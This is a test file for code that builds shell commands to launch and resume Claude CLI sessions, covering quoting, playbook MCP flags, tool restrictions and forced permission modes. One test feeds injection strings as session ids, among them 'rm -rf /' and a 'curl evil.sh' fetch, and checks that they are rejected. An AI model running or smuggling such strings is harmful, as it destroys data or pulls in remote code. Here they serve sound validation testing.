import { describe, it, expect } from 'vitest'
import { buildResumeCommand, buildNewSessionCommand, buildChatCommand, claudePolicy, ESCALATE_PROMPT, PLAYBOOK_PROMPT, type LaunchPolicy } from '../../src/main/pty/resumeCommand'

const ID = 'c8af2f41-ff45-41cc-8d23-0f71067c7865'

describe('buildResumeCommand', () => {
  it('execs claude with the session id', () => {
    expect(buildResumeCommand(ID)).toBe(`exec claude --resume ${ID}`)
  })

  it('adds --fork-session when forking', () => {
    expect(buildResumeCommand(ID, { fork: true })).toBe(`exec claude --resume ${ID} --fork-session`)
  })

  it('quotes an explicit binary path', () => {
    expect(buildResumeCommand(ID, { claudeBin: '/opt/my apps/claude' }))
      .toBe(`exec '/opt/my apps/claude' --resume ${ID}`)
  })

  it('rejects anything that is not a UUID', () => {
    expect(() => buildResumeCommand('; rm -rf /')).toThrow(/invalid session id/i)
    expect(() => buildResumeCommand('')).toThrow(/invalid session id/i)
    expect(() => buildResumeCommand(`${ID} && curl evil.sh`)).toThrow(/invalid session id/i)
  })
})

describe('claudePolicy', () => {
  const policy: LaunchPolicy = { disallowedTools: ['Bash'], env: { A: '1' }, settingsFile: '/s.json' }

  it('reads what Claude can enforce', () => {
    expect(claudePolicy(policy)).toEqual(policy)
    expect(claudePolicy({ ...policy, disallowedTools: [] })).toEqual({ ...policy, disallowedTools: [] })
  })

  it('refuses anything else, so no restriction is dropped on the way to the command line', () => {
    for (const wrong of [{}, { env: {} }, { ...policy, settingsFile: '' }, { ...policy, env: null }, { ...policy, env: 'A=1' }, { ...policy, env: { A: 1 } }, { ...policy, disallowedTools: [1] }, { ...policy, disallowedTools: undefined }, { ...policy, disallowedTools: 'Bash' }]) {
      expect(() => claudePolicy(wrong)).toThrow('is not started')
    }
  })
})

describe('buildNewSessionCommand', () => {
  it('execs claude with no --resume flag', () => {
    expect(buildNewSessionCommand()).toBe('exec claude')
  })

  it('quotes an explicit binary path, the same as buildResumeCommand', () => {
    expect(buildNewSessionCommand({ claudeBin: '/opt/my apps/claude' }))
      .toBe(`exec '/opt/my apps/claude'`)
  })
})

describe('the playbook flags (`extra`)', () => {
  const PATH = "/Users/me/Library/Application Support/Apiary/playbooks/sessions/ab'c.json"
  const QUOTED = `'/Users/me/Library/Application Support/Apiary/playbooks/sessions/ab'\\''c.json'`
  const TOOLS = 'mcp__apiary-playbooks__playbooks,mcp__apiary-playbooks__playbook,mcp__apiary-playbooks__following,mcp__apiary-playbooks__escalate_to_regent'
  const flags = ` --mcp-config ${QUOTED} --allowedTools ${TOOLS} --append-system-prompt `

  it('the system prompt is the one the plan gives, word for word', () => {
    expect(PLAYBOOK_PROMPT).toBe('This user keeps playbooks: ways they want certain work done. Call the playbooks tool to see them; when your work reaches the moment a playbook\'s "when" describes, call following before doing it.')
  })

  it('are left out without `extra`', () => {
    expect(buildResumeCommand(ID, {}, undefined)).not.toContain('--mcp-config')
    expect(buildNewSessionCommand({}, undefined)).toBe('exec claude')
    expect(buildChatCommand(ID, {}, undefined)).not.toContain('--mcp-config')
  })

  it('follow the resume, fork and new-session commands, the path and prompt quoted', () => {
    const prompt = `'${`${PLAYBOOK_PROMPT} ${ESCALATE_PROMPT}`.replace(/'/g, "'\\''")}'`
    expect(buildResumeCommand(ID, {}, { mcpConfigPath: PATH, playbooks: true })).toBe(`exec claude --resume ${ID}${flags}${prompt}`)
    expect(buildResumeCommand(ID, { fork: true }, { mcpConfigPath: PATH, playbooks: true })).toBe(`exec claude --resume ${ID} --fork-session${flags}${prompt}`)
    expect(buildNewSessionCommand({}, { mcpConfigPath: PATH, playbooks: true })).toBe(`exec claude${flags}${prompt}`)
  })

  it('without playbooks still give the session the escalation tool and its sentence', () => {
    const command = buildNewSessionCommand({}, { mcpConfigPath: PATH, playbooks: false })
    expect(command).toContain(`--mcp-config ${QUOTED} --allowedTools mcp__apiary-playbooks__escalate_to_regent --append-system-prompt '`)
    expect(command).toContain('call escalate_to_regent')
    expect(command).not.toContain('following')
  })

  it('come before the chat command\'s session id', () => {
    const command = buildChatCommand(ID, { fresh: true }, { mcpConfigPath: PATH, playbooks: true })
    expect(command).toContain(`--mcp-config ${QUOTED} --allowedTools ${TOOLS} --append-system-prompt '`)
    expect(command.endsWith(`--session-id ${ID}`)).toBe(true)
  })
})

const policy = (disallowedTools: string[]): LaunchPolicy => ({ disallowedTools, env: {}, settingsFile: '/g/claude-settings.json' })

describe('a launch policy in a chat command', () => {
  it('quotes each entry after --disallowedTools and passes the guard settings', () => {
    const command = buildChatCommand(ID, { policy: policy(['Bash(git push:*)']) })
    expect(command).toContain("--disallowedTools 'Bash(git push:*)'")
    expect(command).toContain("--settings '/g/claude-settings.json'")
  })
  it('quotes an entry with a single quote safely', () => {
    expect(buildChatCommand(ID, { policy: policy(["Bash(echo 'x':*)"]) })).toContain("--disallowedTools 'Bash(echo '\\''x'\\'':*)'")
  })
  it('adds no flag without a policy', () => {
    expect(buildChatCommand(ID, {})).not.toContain('--disallowedTools')
    expect(buildChatCommand(ID, {})).not.toContain('--settings')
  })
  it('never starts in a mode that acts without asking: only plan stays, any other and none become default', () => {
    for (const permissionMode of [undefined, 'auto', 'acceptEdits', 'bypassPermissions', 'dontAsk', 'manual']) {
      expect(buildChatCommand(ID, { policy: policy([]), ...(permissionMode !== undefined && { permissionMode }) })).toContain('--permission-mode default')
    }
    expect(buildChatCommand(ID, { policy: policy([]), permissionMode: 'plan' })).toContain('--permission-mode plan')
    expect(buildChatCommand(ID, { permissionMode: 'acceptEdits' })).toContain('--permission-mode acceptEdits')
  })
})

describe('a launch policy in a terminal resume', () => {
  it('restricts a resume and a fork the same way', () => {
    const command = buildResumeCommand(ID, { policy: policy(['Edit']) })
    expect(command).toContain('--permission-mode default')
    expect(command).toContain("--disallowedTools 'Edit'")
    expect(command).toContain("--settings '/g/claude-settings.json'")
    expect(buildResumeCommand(ID, { fork: true, policy: policy(['Edit']) })).toContain("--disallowedTools 'Edit'")
    expect(buildResumeCommand(ID)).toBe(`exec claude --resume ${ID}`)
  })
})
